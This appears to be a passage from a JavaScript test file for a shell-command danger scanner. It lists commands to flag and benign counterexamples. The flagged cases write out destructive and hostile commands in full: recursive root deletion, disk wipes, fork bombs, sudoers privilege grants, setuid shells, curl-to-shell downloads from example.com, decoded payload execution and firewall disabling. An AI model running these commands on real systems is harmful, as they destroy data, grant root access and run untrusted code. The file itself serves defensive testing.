'use strict';

/* Corpus for the dangerous-command detector (scanDangerous).
   danger(code, reason, opts): the scan MUST report a match whose reason matches `reason`
     (a regex over the Spanish reason key) on every line in opts.lines (default: line 0).
   safe(code, opts): the scan MUST report nothing.
   opts.lang is 'bash' (default) or 'python'. Every case is a complete script, so a multi-line
   case also exercises the line-joining of buildDangerScanUnits. */

const R = {
  rootRm: /raíz del sistema \(borrado total\)/,
  rmVar: /rm -rf con una variable/,
  rmForce: /Eliminación recursiva forzada/,
  rmCritical: /Eliminación directa de un archivo crítico/,
  findRoot: /find sobre la raíz del sistema con -delete/,
  findBroad: /find sobre tu carpeta personal o un directorio del sistema/,
  findExec: /find sobre la raíz del sistema con -exec/,
  mvNull: /Mueve archivos a \/dev\/null/,
  dd: /dispositivo de bloque \(dd\)/,
  mkfs: /Formateo de/,
  diskOps: /Operación destructiva sobre discos/,
  partTable: /tabla de particiones/,
  fork: /^Fork bomb$/,
  chmod777: /Permisos 777 recursivos/,
  chSystem: /Cambio recursivo de permisos o propietario/,
  setuid: /bit setuid/,
  curlSh: /pipe a shell \(curl/,
  wgetSh: /pipe a shell \(wget/,
  interp: /pipe a un intérprete/,
  procSub: /sustitución de proceso/,
  cmdSub: /sustitución de comandos/,
  decoded: /Carga útil decodificada/,
  inlineExec: /intérprete en línea/,
  evalSh: /^eval sobre datos/,
  overwriteCritical: /Sobrescritura directa de un archivo crítico/,
  etcWrite: /archivo de configuración bajo \/etc/,
  diskWrite: /Sobrescritura directa de un disco/,
  sysrq: /sysrq-trigger/,
  killAll: /Termina todos los procesos/,
  shred: /\(shred\)/,
  wipefs: /\(wipefs\)/,
  parted: /parted --script/,
  crontab: /tareas programadas del usuario/,
  firewall: /Desactiva o vacía las reglas del firewall/,
  fwPolicy: /política por defecto del firewall/,
  mac: /SELinux o AppArmor/,
  aptForce: /Opción --force de apt o dpkg/,
  sigOff: /Verificación de firmas de paquetes desactivada/,
  depsSkip: /Se omiten comprobaciones de dependencias o conflictos/,
  archPartial: /Actualización parcial en Arch/,
  tls: /certificados TLS desactivada/,
  pkexec: /pkexec/,
  userdel: /junto con su carpeta personal/,
  pyRmtreeRoot: /shutil\.rmtree apuntando a la raíz/,
  pyRmtree: /\(shutil\.rmtree\)/,
  pyOsSystem: /os\.system u os\.popen con un argumento que no es un literal/,
  pyShell: /shell=True/,
  pyEval: /^eval\(\) sobre datos/,
  pyExec: /^exec\(\) sobre datos/,
  pyPickle: /Deserialización insegura/,
  pyChmod: /os\.chmod/,
  pyYaml: /yaml\.load sin SafeLoader/,
  pyTls: /Verificación TLS desactivada/,
  luaEval: /^eval\(\) sobre datos/,
  luaCmd: /Ejecución de un comando con una cadena construida/,
  cCmd: /Ejecución de un comando con una cadena construida/,
  cGets: /^gets\(\) no limita/,
  cRecursive: /Eliminación recursiva de una carpeta \(fs\.rm/,
  cChmod: /Permisos 777 \(inseguro\) vía chmod/,
  cTls: /^Verificación TLS desactivada/,
  javaDeser: /^Deserialización insegura \(ObjectInputStream/,
  javaForName: /^Class\.forName con un nombre/
};

const cases = [];
function danger(code, reason, opts = {}){ cases.push({kind: 'danger', code, reason, lines: opts.lines || [0], lang: opts.lang || 'bash', note: opts.note || ''}); }
function safe(code, opts = {}){ cases.push({kind: 'safe', code, lang: opts.lang || 'bash', note: opts.note || ''}); }

// ---- rm: root, variables, critical files --------------------------------------------------
danger('rm -rf /', R.rootRm);
danger('rm -rf /*', R.rootRm);
danger('rm -fr /', R.rootRm);
danger('rm -r -f /', R.rootRm);
danger('rm -Rf /', R.rootRm);
danger('rm --recursive --force /', R.rootRm);
danger('rm -rf --no-preserve-root /', R.rootRm);
danger('sudo rm -rf /', R.rootRm);
danger('sudo rm -rf --no-preserve-root /', R.rootRm);
danger('rm -rf -- /', R.rootRm);
danger('rm -rf "/"', R.rootRm);
danger("rm -rf '/'", R.rootRm);
danger('\\rm -rf /', R.rootRm);
danger('command rm -rf /', R.rootRm);
danger('/bin/rm -rf /', R.rootRm);
danger('rm -rf / --one-file-system', R.rootRm);
danger('cd /tmp && rm -rf /', R.rootRm);
danger('true; rm -rf /*', R.rootRm);
danger('rm -r /', R.rootRm);
danger('rm -rf $HOME', R.rmVar);
danger('rm -rf "$DIR"/*', R.rmVar);
danger('rm -rf ${BUILD_DIR}', R.rmVar);
danger('rm -rf $PREFIX/', R.rmVar);
danger('rm -rf /tmp/build', R.rmForce);
danger('rm -rf ~/Downloads/*', R.rmForce);
danger('rm -rf ./*', R.rmForce);
danger('rm -rf .', R.rmForce);
danger('rm -rf *', R.rmForce);
danger('rm -f -R dir', R.rmForce);
danger('rm --force --recursive dir', R.rmForce);
danger('rm -rf /usr', R.rmForce);
danger('rm -rf /etc/*', R.rmForce);
danger('rm -f /etc/passwd', R.rmCritical);
danger('rm /etc/shadow', R.rmCritical);
danger('rm -f /etc/sudoers', R.rmCritical);
danger('rm -f /boot/vmlinuz-6.8.0-45-generic', R.rmCritical);
danger('rm /bin/sh', R.rmCritical);
danger('rm -rf \\\n  /', R.rootRm, {note: 'line continuation'});
danger('find / -delete', R.findRoot);
danger('find / -type f -name "*.log" -delete', R.findRoot);
danger('sudo find / -name "*.bak" -delete', R.findRoot);
danger('find / -type f -exec rm -f {} +', R.findExec);
danger('find / -name "*.tmp" -exec rm {} \\;', R.findExec);
danger('find / -mount -exec shred {} \\;', R.findExec);
danger('find ~ -delete', R.findBroad);
danger('find $HOME -type f -delete', R.findBroad);
danger('find /home -delete', R.findBroad);
danger('find ~ -type f -delete', R.findBroad);
danger('find /usr -type f -exec rm -f {} +', R.findBroad);
danger('find /etc -name "*.conf" -delete', R.findBroad);
danger('mv * /dev/null', R.mvNull);
danger('mv ~/Documents /dev/null', R.mvNull);

// ---- rm and friends: harmless -------------------------------------------------------------
safe('rm file.txt');
safe('rm -f /tmp/app.lock');
safe('rm -r build');
safe('rm -i *.bak');
safe('rm -v ~/old.log');
safe('rm -f ~/Documents/final-report.pdf', {note: 'a hyphen inside a file name is not a flag'});
safe('rm -f /var/log/my-service-error.log', {note: 'a hyphen inside a file name is not a flag'});
safe('rm -f build-artifacts/frontend-bundle.js');
safe('rm -f /tmp/some-archive.tar.gz /tmp/other-file.zip');
safe('rm -f -- -rf');
safe('rmdir /tmp/empty');
safe('ls -la /');
safe('find /var/log -name "*.gz" -mtime +30 -print');
safe('find /tmp -type f -mtime +7 -delete');
safe('find /home -name "*.jpg" -delete', {note: 'a name filter makes the deletion targeted'});
safe('find ~ -name "*.tmp" -mtime +30 -delete');
safe('find /usr/local/share/app -type f -delete');
safe('find /var/log -name "*.log" -exec gzip {} \\;');
safe('find . -name "*.pyc" -print');
safe('find / -name "*.conf" -print');
safe('find /home -maxdepth 1 -type d');
safe('mv old.txt new.txt');
safe('mv ~/Downloads/*.pdf ~/Documents/');
safe('echo "removed" > /dev/null');
safe('# rm -rf /  (comment: never executed)');
safe('  # sudo rm -rf --no-preserve-root /');
safe('echo "Finished. Remove the old copy yourself with rm -rf ~/backup.old"', {note: 'message text, not a command'});
safe('printf "Do not run: rm -rf /\\n"', {note: 'message text, not a command'});
safe("echo 'Never pipe curl into sh'", {note: 'message text, not a command'});

// ---- disks and filesystems ----------------------------------------------------------------
danger('dd if=/dev/zero of=/dev/sda', R.dd);
danger('dd if=/dev/zero of=/dev/sda bs=1M count=10', R.dd);
danger('dd of=/dev/sdb if=ubuntu.iso bs=4M status=progress', R.dd);
danger('sudo dd if=/dev/urandom of=/dev/nvme0n1', R.dd);
danger('dd if=image.img of="/dev/sdc" conv=fsync', R.dd);
danger('dd if=/dev/zero of=/dev/mmcblk0 bs=512 count=1', R.dd);
danger('mkfs.ext4 /dev/sdb1', R.mkfs);
danger('mkfs -t ext4 /dev/sda1', R.mkfs);
danger('sudo mkfs.vfat -F 32 /dev/sdc1', R.mkfs);
danger('mkswap /dev/sda2', R.mkfs);
danger('mke2fs -j /dev/sdb', R.mkfs);
danger('mkfs.btrfs -f disk.img', R.mkfs);
danger('blkdiscard /dev/sdb', R.diskOps);
danger('lvremove -f vg0/root', R.diskOps);
danger('vgremove -f vg0', R.diskOps);
danger('pvremove /dev/sdb1', R.diskOps);
danger('zpool destroy tank', R.diskOps);
danger('zfs destroy -r tank/data', R.diskOps);
danger('cryptsetup luksFormat /dev/sdb1', R.diskOps);
danger('cryptsetup luksErase /dev/sdb1', R.diskOps);
danger('nvme format /dev/nvme0n1', R.diskOps);
danger('sgdisk --zap-all /dev/sda', R.diskOps);
danger('hdparm --user-master u --security-erase NULL /dev/sdb', R.diskOps);
danger('mdadm --zero-superblock /dev/sdb1', R.diskOps);
danger('mdadm --create /dev/md0 --level=1 --raid-devices=2 /dev/sdb /dev/sdc', R.diskOps);
danger('badblocks -wsv /dev/sdb', R.diskOps);
danger('sfdisk /dev/sda < layout.txt', R.partTable);
danger('sudo sgdisk -o /dev/sdb', R.partTable);
danger('sgdisk -n 1:0:0 /dev/sdb', R.partTable);
danger('sgdisk --clear /dev/sdb', R.partTable);
danger('parted -s /dev/sdb mklabel gpt', R.parted);
danger('parted /dev/sdb --script mkpart primary ext4 0% 100%', R.parted);
danger('wipefs -a /dev/sdb', R.wipefs);
danger('wipefs --all --force /dev/sdb1', R.wipefs);
danger('wipefs -fa /dev/sdb', R.wipefs);
danger('shred -n 3 -z /dev/sdb', R.shred);
danger('shred -u secrets.txt', R.shred);
danger('cat image.iso > /dev/sdb', R.diskWrite);
danger('echo x > /dev/sda', R.diskWrite);
danger('pv image.iso | sudo tee /dev/sdb > /dev/null', R.diskWrite);
danger('cat /dev/zero > /dev/nvme0n1', R.diskWrite);
danger('cp image.img /dev/sdb', R.diskWrite);
danger('sudo cp -f backup.img /dev/mmcblk0', R.diskWrite);
danger('rsync -a image.img /dev/sdc', R.diskWrite);
danger('cat /dev/null > /etc/passwd', R.overwriteCritical);
danger('echo "" > /etc/fstab', R.overwriteCritical);
danger('echo "x ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers', R.overwriteCritical);
danger('echo foo | sudo tee /etc/shadow', R.overwriteCritical);
danger('sudo tee -a /etc/sudoers < rules', R.overwriteCritical);
danger('cp new_passwd /etc/passwd', R.overwriteCritical);
danger('mv hosts.new /etc/ld.so.preload', R.overwriteCritical);
danger('echo "u ALL=(ALL) NOPASSWD:ALL" > /etc/sudoers.d/u', R.overwriteCritical);
danger('echo x | sudo tee /etc/sudoers.d/90-user', R.overwriteCritical);
danger('rm /etc/sudoers.d/90-user', R.rmCritical);
danger('sudo cp /etc/fstab /etc/fstab.bak', R.etcWrite, {note: 'a backup copy is only the generic /etc warning'});
danger('echo x > /etc/fstab.bak', R.etcWrite, {note: 'a backup copy is only the generic /etc warning'});
danger('sudo cp /etc/hosts /etc/hosts.bak', R.etcWrite);
danger('echo b > /proc/sysrq-trigger', R.sysrq);
danger('echo c | sudo tee /proc/sysrq-trigger', R.sysrq);
danger('kill -9 -1', R.killAll);
danger('sudo kill -KILL -1', R.killAll);
danger('killall5 -9', R.killAll);

safe('dd if=/dev/zero of=/tmp/test.img bs=1M count=100');
safe('dd if=/dev/urandom of=/dev/null bs=1M count=10');
safe('dd if=/dev/sda of=backup.img bs=4M status=progress');
safe('dd if=/dev/zero of=swapfile bs=1M count=1024 status=none');
safe('dd if=/dev/zero bs=1 count=1 2>/dev/null | wc -c');
safe('cp /dev/sda mbr.bak');
safe('cp image.img ~/Backups/');
safe('cat /dev/sdb | gzip > disk.img.gz');
safe('pv /dev/sda > disk.img');
safe('lsblk -f');
safe('fdisk -l /dev/sda');
safe('sfdisk -d /dev/sda > layout.txt');
safe('sfdisk --list /dev/sda');
safe('sgdisk -p /dev/sda');
safe('parted /dev/sda print');
safe('wipefs /dev/sdb');
safe('wipefs --no-act -a /dev/sdb');
safe('mdadm --detail /dev/md0');
safe('badblocks -sv /dev/sdb');
safe('zfs list');
safe('blkid /dev/sda1');
safe('mount /dev/sdb1 /mnt/usb');
safe('echo hi > /dev/null');
safe('some_cmd 2>/dev/null');
safe('some_cmd &>/dev/null');
safe('some_cmd >/dev/stderr');
safe('echo x > /dev/tty');
safe('exec 3>/dev/null');
safe('cat /etc/os-release');
safe('cat /etc/passwd');
safe('grep root /etc/passwd');
safe('cp /etc/passwd ~/passwd.copy');
safe('cp /etc/fstab ~/fstab.bak');
safe('rm /etc/fstab.bak');
safe('echo test >> ~/.bashrc');
safe('echo x > /tmp/out.txt');
safe('kill -9 1234');
safe('kill -HUP $(cat /run/app.pid)');
safe('pkill -f myapp');

// ---- fork bombs ---------------------------------------------------------------------------
danger(':(){ :|:& };:', R.fork);
danger(':(){:|:&};:', R.fork);
danger('bomb() { bomb | bomb & }; bomb', R.fork);
danger('f(){ f|f& };f', R.fork);
danger('function bomb { bomb | bomb & }; bomb', R.fork);
danger('function bomb() { bomb | bomb & }; bomb', R.fork);
danger('bomb() {\n  bomb | bomb &\n}\nbomb', R.fork, {note: 'multi-line definition'});
danger('echo start\n:() {\n  : | : &\n};:', R.fork, {lines: [1], note: 'multi-line definition after other code'});
danger('while true; do "$0" & done', R.fork);
danger('while :; do bash "$0" & done', R.fork);
danger('import os\nwhile True: os.fork()', R.fork, {lines: [1], lang: 'python'});
danger('import os\nwhile True:\n    os.fork()', R.fork, {lines: [1], lang: 'python', note: 'multi-line loop'});
danger('import os\nwhile 1:\n    os.fork()\n', R.fork, {lines: [1], lang: 'python'});

safe('worker() { sleep 1; echo done; }\nworker &\nwait');
safe('cleanup() { rm -f "$tmp"; }\ntrap cleanup EXIT');
safe('while true; do sleep 60; done');
safe('while read -r line; do echo "$line" & done < list.txt\nwait');
safe('"$0" --help');
safe('# :(){ :|:& };:\necho ok', {note: 'a commented-out fork bomb is not executed'});
safe('# while true; do "$0" & done\necho ok');
safe('# while True: os.fork()\nprint(1)', {lang: 'python'});
safe('self="$0"\necho "Usage: $self [options]"');
safe('import os\npid = os.fork()\nif pid == 0:\n    os._exit(0)', {lang: 'python'});

// ---- permissions --------------------------------------------------------------------------
danger('chmod -R 777 /', R.chmod777);
danger('chmod -R 777 .', R.chmod777);
danger('chmod 777 -R /var/www', R.chmod777);
danger('chmod -R a+rwx ~/project', R.chmod777);
danger('chmod -R 666 data', R.chmod777);
danger('chmod --recursive 0777 /srv', R.chmod777);
danger('sudo chmod -R 777 /tmp/shared', R.chmod777);
danger('chmod -R 644 /', R.chSystem);
danger('chmod -R 000 /etc', R.chSystem);
danger('chmod -R 755 /usr', R.chSystem);
danger('chown -R root:root /', R.chSystem);
danger('chown -R $USER:$USER /home', R.chSystem);
danger('chown -R nobody /*', R.chSystem);
danger('chgrp -R users /var', R.chSystem);
danger('chown --recursive user: /boot', R.chSystem);
danger('chmod u+s /bin/bash', R.setuid);
danger('chmod +s /usr/bin/find', R.setuid);
danger('chmod 4755 /bin/sh', R.setuid);
danger('sudo chmod 6755 /usr/local/bin/helper', R.setuid);
danger('chmod a+s /bin/cp', R.setuid);
danger('chmod g+s,u+s /usr/bin/x', R.setuid);
danger('chmod 04755 /usr/local/bin/x', R.setuid);
danger('chmod -v u=rwxs /opt/x', R.setuid);

safe('chmod +x script.sh');
safe('chmod 755 file');
safe('chmod 600 ~/.ssh/id_ed25519');
safe('chmod 644 /etc/hosts.local ');
safe('chmod -R 755 ./dist');
safe('chmod -R u+rwX ~/data');
safe('chmod 2775 /srv/shared');
safe('chmod g+s /srv/shared');
safe('chmod 1777 /tmp/shared');
safe('chmod u-s /usr/bin/x');
safe('chmod 0755 script.sh');
safe('chmod u=rwx,g=rx,o= private_dir');
safe('chmod 2755 /srv/app');
safe('chown user file');
safe('chown -R "$USER:$USER" ~/project');
safe('chown -R www-data:www-data /var/www/html');
safe('chown -R $USER /usr/local/share/app');
safe('chown root:root /usr/local/bin/tool');

// ---- remote and obfuscated execution ------------------------------------------------------
danger('curl https://example.com/install.sh | sh', R.curlSh);
danger('curl -fsSL https://example.com/i.sh | bash', R.curlSh);
danger('curl -s https://example.com/i.sh|bash', R.curlSh);
danger('curl https://example.com/i.sh | sudo bash', R.curlSh);
danger('curl -fsSL https://example.com/i.sh | sudo -E bash -', R.curlSh);
danger('curl https://example.com/i.sh | sudo -- bash -s -- --yes', R.curlSh);
danger('curl https://example.com/i.sh | /bin/bash', R.curlSh);
danger('curl https://example.com/i.sh | env bash', R.curlSh);
danger('curl https://example.com/i.sh | env VAR=1 bash', R.curlSh);
danger('curl https://example.com/i.sh | env -i PATH=/usr/bin bash', R.curlSh);
danger('curl https://example.com/i.sh | env A="x y" -u HOME sh', R.curlSh, {note: 'quoted value, option with its own argument'});
danger('curl https://example.com/i.sh | zsh', R.curlSh);
danger('curl https://example.com/i.sh | dash', R.curlSh);
danger('curl https://example.com/i.sh | tee /tmp/i.sh | sh', R.curlSh);
danger('curl https://example.com/i.sh.gz | gunzip | sh', R.curlSh);
danger('curl -fsSL https://example.com/i.sh \\\n  | sh', R.curlSh, {note: 'pipe on the next line'});
danger('curl -fsSL https://example.com/i.sh |\n  sudo bash', R.curlSh, {note: 'trailing pipe'});
danger('wget -qO- https://example.com/i.sh | sh', R.wgetSh);
danger('wget -O - https://example.com/i.sh | sudo bash', R.wgetSh);
danger('wget -qO- https://example.com/i.sh | env DEBUG=1 sh', R.wgetSh);
danger('curl https://example.com/x.py | python3', R.interp);
danger('curl https://example.com/x.py | python3 -', R.interp);
danger('wget -qO- https://example.com/x.pl | perl', R.interp);
danger('curl https://example.com/x.rb | sudo ruby', R.interp);
danger('curl https://example.com/x.lua | lua', R.interp);
danger('wget -qO- https://example.com/x.lua | sudo lua5.4 -', R.interp);
danger('curl https://example.com/x.js | nodejs', R.interp);
danger('bash -c "curl -s https://example.com/x.py | python3"', R.interp);
danger("sh -c 'wget -qO- https://example.com/x.pl | perl'", R.interp);
danger('su -c "curl -s https://example.com/x.py | python3 -" nobody', R.interp);
danger('ssh host "curl -s https://example.com/x.rb | ruby"', R.interp);
danger('curl -s https://example.com/x.py | python3 - --user', R.interp);
danger('curl -s https://example.com/x.py | python3 >/dev/null', R.interp);
danger('curl -s https://example.com/x.py | python3 2>&1', R.interp);
danger('curl -s https://example.com/x.py | sudo python3 -u', R.interp);
danger('curl -s https://example.com/x.py | python3 # install', R.interp);
danger('out=`curl -s https://example.com/x.py | python3`', R.interp);
danger('curl -s https://example.com/x.lua | luajit', R.interp);
danger('os.system("curl -s https://example.com/x.py | python3")', R.interp, {lang: 'python'});
danger('curl -s https://example.com/x.py | env VAR=1 python3', R.interp);
danger('curl -s https://example.com/x.py | env -u HOME PYTHONPATH=/tmp python3 -', R.interp);
danger('wget -qO- https://example.com/x.pl | env -i perl', R.interp);
danger('curl -s https://example.com/x.py | sudo env VAR=1 python3', R.interp);
danger('bash -c "curl -s https://example.com/x.py | env VAR=1 python3"', R.interp);
danger('bash <(curl -s https://example.com/i.sh)', R.procSub);
danger('sudo bash <(wget -qO- https://example.com/i.sh)', R.procSub);
danger('source <(curl -s https://example.com/env.sh)', R.procSub);
danger('. <(curl -s https://example.com/env.sh)', R.procSub);
danger('bash -c "$(curl -fsSL https://example.com/i.sh)"', R.cmdSub);
danger("sh -c '$(wget -qO- https://example.com/i.sh)'", R.cmdSub);
danger('bash -c "$(echo Y2F0IC9ldGMvc2hhZG93 | base64 -d)"', R.decoded);
danger('echo cm0gLXJmIH4= | base64 -d | sh', R.decoded);
danger('echo cm0gLXJmIH4= | base64 --decode | bash', R.decoded);
danger('base64 -d <<< "cm0gLXJmIH4=" | sh', R.decoded);
danger('echo 726d202d7266207e | xxd -r -p | sh', R.decoded);
danger('eval "$(curl -fsSL https://example.com/env.sh)"', R.evalSh);
danger('eval "$cmd"', R.evalSh);
danger('eval $(echo "$input")', R.evalSh);
danger('eval "$(ssh-agent -s; /tmp/payload.sh)"', R.evalSh, {note: 'a second command inside the substitution'});
danger('eval "$(ssh-agent /tmp/payload.sh)"', R.evalSh, {note: 'ssh-agent runs its argument'});
danger('eval "$(starship init bash) $extra"', R.evalSh, {note: 'text concatenated after the closing parenthesis'});
danger('eval "$(starship init bash)$extra"', R.evalSh);
danger('eval "$(zoxide init bash)" "$extra"', R.evalSh, {note: 'extra eval argument'});
danger('eval "$(/tmp/pyenv init -)"', R.evalSh, {note: 'binary outside the system directories'});
danger('eval "$(pyenv init - $(cat /tmp/x))"', R.evalSh, {note: 'nested substitution in the arguments'});
danger('eval "$(LD_PRELOAD=/tmp/x.so lesspipe)"', R.evalSh, {note: 'environment variable outside the closed list'});
danger('eval "$(SHELL=/tmp/evil lesspipe)"', R.evalSh);
danger('eval "$(brew install foo)"', R.evalSh, {note: 'listed tool, subcommand not on the list'});
danger('eval "$(direnv hook bash | tee /tmp/x)"', R.evalSh);
danger('eval "$(dircolors -b $file)"', R.evalSh);
danger('eval "`curl http://example.com/x`"', R.evalSh);
danger('eval "$(pyenv init -)"; eval "$payload"', R.evalSh, {note: 'a stock line does not exempt a later eval'});
danger('python3 -c "import base64;exec(base64.b64decode(\'cHJpbnQoMSk=\'))"', R.inlineExec);
danger("perl -e 'eval(pack(\"H*\", $ARGV[0]))' 70726e74", R.inlineExec);
danger("ruby -e 'eval(STDIN.read)'", R.inlineExec);
danger("node -e 'eval(process.argv[1])' x", R.inlineExec);
danger("perl -e 'eval $ARGV[0]'", R.inlineExec, {note: 'eval $var form: must not be reported with the generic eval reason'});
danger("ruby -e 'eval $stdin.read'", R.inlineExec);
danger("nodejs -e 'eval(process.argv[1])' x", R.inlineExec);
danger("php -r 'eval($_GET[\"c\"]);'", R.inlineExec);
danger("perl -le 'eval(shift)' \"$1\"", R.inlineExec, {note: 'clustered flags'});
danger("perl -Mstrict -e 'eval($ARGV[0])' \"$1\"", R.inlineExec);
danger("python3 -u -c 'exec(open(\"/tmp/p.py\").read())'", R.inlineExec);
danger("cd /tmp && python3 -c \"exec(input())\" && echo done", R.inlineExec, {note: 'inside a longer command line'});
danger('lua -e "load(x)()"', R.inlineExec);
danger("lua5.4 -e 'dofile(arg[1])' \"$1\"", R.inlineExec);
danger('curl -s https://example.com/a | lua -e "load(io.read(\'a\'))()"', R.inlineExec);
danger("lua -e \"dofile('$1')\"", R.inlineExec, {note: 'the shell fills the literal in'});
danger('luajit -l socket -e "loadstring(arg[1])()" "$1"', R.inlineExec);
danger('echo 726d202d7266207e | xxd -rp | bash', R.decoded);
danger('xxd -p -r payload.hex | sudo sh', R.decoded);
danger('echo cm0gLXJmIH4= | base64 -d | env VAR=1 bash', R.decoded);
danger('xxd -r -p payload.hex | env -i sh', R.decoded);
danger('openssl enc -d -aes-256-cbc -in payload.enc | env A=1 bash', R.decoded);
danger('echo 636174 | xxd -r -p | gzip -d | sh', R.decoded, {note: 'decoder, then more stages, then the shell'});
danger('echo U2FsdGVk | openssl enc -d -base64 -A | sh', R.decoded);
danger('openssl enc -d -aes-256-cbc -in payload.enc -pass pass:x | bash', R.decoded);
danger('sh -c "$(xxd -r -p payload.hex)"', R.decoded);
danger("bash -c \"$(openssl base64 -d -in payload.b64)\"", R.decoded);
danger('bash -lc "$(echo Y2F0IC9ldGMvc2hhZG93 | base64 -d)"', R.decoded, {note: 'clustered -lc flags'});

safe('curl -fsSL https://example.com/file.tar.gz -o /tmp/file.tar.gz');
safe('curl https://example.com/api | jq .');
safe('curl -s https://example.com/api | python3 -m json.tool');
safe('curl -s https://example.com/api | env LC_ALL=C python3 -m json.tool');
safe("curl -s https://example.com/api | env -u HOME perl -pe 's/a/b/'");
safe('curl -s https://example.com/list | env A=1 shuf -n 1');
safe('curl -s https://example.com/list | env A=python3 cat');
safe('curl -s https://example.com/i.sh | env -i sha256sum');
safe('env VAR=1 bash install.sh', {note: 'env without a pipe from the network'});
safe('curl -s https://example.com/api | lua parse.lua');
safe('curl -s https://example.com/api | python3 -m json.tool >out.json');
safe('curl -s https://example.com/api | python3 parse.py 2>&1');
safe('curl -s https://example.com/api | python3 -u parse.py');
safe('curl -s https://example.com/api | python3 - <<< "print(1)"');
safe("curl -s https://example.com/api | perl -pe 's/a/b/' >out.txt");
safe('curl -s https://example.com/list | grep -E "a|python"');
safe('bash -c "echo ok" && curl -s https://example.com/list | grep -E "a|python"');
safe('curl -s https://example.com/api | grep version');
safe('curl -s https://example.com/api | tee response.json');
safe('curl -L https://example.com/app.tar.gz | sudo tar -xz -C /opt');
safe('wget -qO- https://example.com/app.tgz | tar xz');
safe('curl -fsSLO https://example.com/i.sh && sha256sum -c i.sh.sha256');
safe('curl -s https://example.com/i.sh | sha256sum');
safe('curl -s https://example.com/i.sh | shellcheck -');
safe('curl -s https://example.com/hosts | ssh server "cat > hosts"');
safe('curl -s https://example.com/list | shuf -n 1');
safe('echo hello | base64');
safe('echo aGVsbG8K | base64 -d');
safe('echo aGVsbG8K | base64 -d > hello.txt');
safe('base64 -d payload.b64 > payload.bin');
safe('eval "$(ssh-agent -s)"');
safe('eval "$(dircolors -b)"');
safe('eval "$(lesspipe)"');
safe('[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"', {note: 'stock Mint/Ubuntu .bashrc'});
safe('test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"', {note: 'stock Mint/Ubuntu .bashrc'});
safe('eval "$(pyenv init -)"');
safe('eval "$(starship init bash)"');
safe('eval "$(direnv hook bash)"');
safe('eval "$(zoxide init bash)"');
safe('eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"');
safe('eval "$(register-python-argcomplete pipx)"');
safe('eval "$(minikube docker-env)"');
safe('eval "$(pyenv virtualenv-init -)"');
safe('eval "$(rbenv init - bash)"');
safe('eval "$(mise activate bash)"');
safe('eval "$(fnm env --use-on-cd)"');
safe('eval "$(thefuck --alias)"');
safe('eval "$(fzf --bash)"');
safe('eval "$(conda shell.bash hook)"');
safe('eval "$(brew shellenv)"');
safe('eval "$(minikube -p dev docker-env)"');
safe('eval $(ssh-agent -s) > /dev/null 2>&1', {note: 'unquoted, redirected'});
safe('eval "$(ssh-agent -s)" && ssh-add ~/.ssh/id_ed25519');
safe('eval "`dircolors -b`"', {note: 'backtick form of the stock .bashrc line'});
safe('python3 -c "print(1 + 1)"');
safe('python3 -c "import json,sys; print(json.load(sys.stdin)[\'v\'])"');
safe("perl -e 'print qq(hello\\n)'");
safe("node -e 'console.log(process.version)'");
safe("python3 -c \"print('exec time')\"", {note: 'exec only inside text, no call'});
safe("python3 -c \"import ast; print(ast.literal_eval('[1, 2]'))\"");
safe("python3 -c \"import sqlite3; c = sqlite3.connect(':memory:'); c.execute('select 1')\"", {note: '.execute( is not exec('});
safe("python3 -c \"x = obj.exec(y)\"", {note: 'method named exec'});
safe("python3 -c \"import os; os.execvp('ls', ['ls'])\"", {note: 'execvp is not exec('});
safe("perl -e 'eval { die 1 }; print $@'", {note: 'eval BLOCK is exception handling'});
safe("perl -e 'eval { risky() } or warn $@'");
safe("ruby -e 'puts evaluate(1)'");
safe("node -e 'console.log(JSON.stringify(process.versions))'");
safe("lua -e \"dofile('config.lua')\"");
safe('lua -e \'dofile("config.lua")\'');
safe('lua -e "dofile(\\"config.lua\\")"');
safe('lua -e "print(load)"');
safe('echo 726d | xxd -r -p | md5sum');
safe('xxd -r -p hex.txt > payload.bin');
safe('xxd file.bin | head');
safe('base64 -d token.b64 | sha256sum');
safe('echo aGk= | base64 -d | shasum -a 256', {note: 'shasum is not sh'});
safe('openssl enc -d -aes-256-cbc -in backup.enc -out backup.tar -pass file:key.txt');
safe('openssl enc -base64 -d -in a.b64 | tar -xz');
safe('sh -c "$(date +%s)"');
safe("ruby -e 'puts RUBY_VERSION'");

// ---- /etc writes (warnings) ---------------------------------------------------------------
danger('echo "vm.swappiness=10" | sudo tee /etc/sysctl.d/99-swap.conf', R.etcWrite);
danger('echo "x" > /etc/hostname', R.etcWrite);
danger('echo "x" >> /etc/hosts', R.etcWrite);
danger("sudo sed -i 's/a/b/' /etc/ssh/sshd_config", R.etcWrite);
danger('sudo cp sshd_config /etc/ssh/sshd_config', R.etcWrite);
danger('sudo install -m 644 app.conf /etc/app/app.conf', R.etcWrite);
danger('curl -fsSL https://example.com/key.asc | sudo tee /etc/apt/trusted.gpg.d/example.asc', R.etcWrite);
danger('sudo cp /etc/passwd /etc/passwd.orig', R.etcWrite, {note: 'a backup under /etc is only a configuration write'});
danger('echo x | sudo tee /etc/fstab.d/10-extra', R.etcWrite, {note: 'a name that merely starts like a critical file'});
danger('echo "u ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers.d/90-u', R.overwriteCritical, {note: 'sudoers drop-ins are critical too'});
danger('echo "x" > /etc/sudoers.d/90-x', R.overwriteCritical);
danger('sudo cp 90-x /etc/sudoers.d/90-x', R.overwriteCritical);
danger('sudo cp backup/fstab /etc/fstab', R.overwriteCritical);
danger('echo x > "/etc/passwd"', R.overwriteCritical, {note: 'quoted destination'});
safe('sudo sed -i "s/a/b/" ~/.config/app.conf');
safe('sudo cp /etc/ssh/sshd_config ~/sshd_config.bak');
safe('grep -v "^#" /etc/ssh/sshd_config');
safe('ls /etc/apt/sources.list.d/');

// ---- network, firewall, security ----------------------------------------------------------
danger('ufw disable', R.firewall);
danger('sudo ufw --force reset', R.firewall);
danger('iptables -F', R.firewall);
danger('sudo iptables -t nat -F', R.firewall);
danger('ip6tables --flush', R.firewall);
danger('iptables -X', R.firewall);
danger('nft flush ruleset', R.firewall);
danger('systemctl stop firewalld', R.firewall);
danger('sudo systemctl disable ufw', R.firewall);
danger('sudo systemctl disable --now ufw', R.firewall);
danger('systemctl mask --now firewalld.service', R.firewall);
danger('systemctl stop nftables', R.firewall);
danger('service ufw stop', R.firewall);
danger('sudo service firewalld stop', R.firewall);
danger('iptables -P INPUT ACCEPT', R.fwPolicy);
